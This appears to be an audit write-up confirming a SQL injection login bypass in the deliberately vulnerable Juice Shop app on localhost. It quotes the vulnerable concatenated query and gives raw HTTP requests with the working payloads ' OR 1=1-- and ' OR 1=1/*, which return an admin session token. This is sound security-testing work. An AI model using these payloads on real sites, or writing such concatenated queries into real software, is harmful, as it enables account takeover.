# H1 audit — independent reproduction

**Hypothesis:** Login endpoint concatenates email/password into a raw SQL string, allowing SQL injection auth bypass to the admin account.  
**Class:** `loginAdminChallenge`  
**Location:** `POST /rest/user/login` (`routes/login.ts` sequelize.query string concat)  
**Auditor method:** Independent raw-HTTP probes + source cross-check (verifier evidence not read)

## Source observation (independent)

In `targets/juice-shop/routes/login.ts`, the login handler builds the auth query by embedding request body fields into a template string:

```typescript
models.sequelize.query(
  `SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`,
  { model: UserModel, plain: true }
)
```

Unescaped `req.body.email` is injected into SQL. A crafted email can close the string, add a tautology, and comment out the password clause. With `plain: true`, Sequelize returns the first matching row — typically the lowest-id user (admin).

## Live reproduction against http://localhost:3000

### Control — invalid credentials

```http
POST /rest/user/login
Content-Type: application/json

{"email":"audit_marker_notreal@example.com","password":"wrongpass"}
```

**Result:** HTTP 401 — `Invalid email or password.`

### Control — admin email, wrong password (no injection)

```http
POST /rest/user/login
Content-Type: application/json

{"email":"admin@juice-sh.op","password":"AUDIT_H1_any_password"}
```

**Result:** HTTP 401 — `Invalid email or password.`  
Confirms admin cannot be reached with that password alone.

### Exploit — auditor-designed SQLi payload

Payload designed from the query shape above (not copied from verifier notes):

- **email:** `' OR 1=1--`
- **password:** `AUDIT_H1_any_password` (arbitrary; password predicate is commented out)

```http
POST /rest/user/login
Content-Type: application/json

{"email":"' OR 1=1--","password":"AUDIT_H1_any_password"}
```

**Result:** HTTP 200

```json
{
  "authentication": {
    "token": "<JWT>",
    "bid": 1,
    "umail": "admin@juice-sh.op"
  }
}
```

Decoded JWT payload (relevant claims):

| Field | Value |
|-------|--------|
| data.id | 1 |
| data.email | admin@juice-sh.op |
| data.role | admin |

Equivalent result with alternate comment syntax `' OR 1=1/*` also returned the admin session (HTTP 200, same umail).

### Success criterion

Independently met: without knowing or using the admin password, a SQL-injection email yields a valid session for `admin@juice-sh.op` (id 1, role `admin`). Baseline and non-injected controls still fail with 401.

## Verdict

**audited-confirmed** — vulnerability is real and independently reproducible.
